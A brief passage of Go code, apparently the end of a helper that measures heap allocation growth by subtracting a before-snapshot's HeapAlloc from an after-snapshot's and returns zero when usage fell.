	if after.HeapAlloc < before.HeapAlloc {
		return 0
	}
	return after.HeapAlloc - before.HeapAlloc
}
